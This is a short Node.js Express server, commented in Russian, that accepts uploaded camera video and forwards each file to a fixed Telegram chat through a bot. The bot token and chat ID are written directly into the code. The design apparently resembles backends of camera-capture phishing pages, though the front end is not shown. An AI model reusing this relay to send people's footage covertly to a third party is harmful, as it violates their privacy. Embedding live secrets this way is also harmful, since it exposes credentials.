const express = require('express');
const multer = require('multer');
const axios = require('axios');
const FormData = require('form-data');
const path = require('path');
const app = express();

const upload = multer({
    storage: multer.memoryStorage(),
    limits: { fileSize: 50 * 1024 * 1024 } // 50 МБ (достаточно для 20 сек HD)
});

const BOT_TOKEN = '8702449207:AAEk2oXTLGOnTBPkXbrYI_ZVbqPy9zE6vj4';
const CHAT_ID = '6699477803';
const TELEGRAM_API = `https://api.telegram.org/bot${BOT_TOKEN}/sendVideo`;

app.use(express.static(path.join(__dirname)));

app.post('/upload', upload.single('video'), async (req, res) => {
    try {
        if (!req.file) return res.status(400).json({ error: 'No video file' });
        console.log(`📥 Получен файл: ${req.file.originalname}, размер: ${req.file.size} байт`);

        const formData = new FormData();
        formData.append('chat_id', CHAT_ID);
        formData.append('video', req.file.buffer, {
            filename: req.file.originalname || 'video.mp4',
            contentType: req.file.mimetype,
        });
        formData.append('caption', req.body.caption || '🎥 Видео с камеры');

        const response = await axios.post(TELEGRAM_API, formData, {
            headers: formData.getHeaders(),
        });

        console.log('✅ Telegram ответ:', response.data);
        res.json({ ok: true, telegramResponse: response.data });
    } catch (error) {
        console.error('❌ Ошибка прокси:', error.message);
        if (error.response) console.error('Детали:', error.response.data);
        res.status(500).json({ error: error.message });
    }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`🚀 Сервер запущен на http://localhost:${PORT}`);
});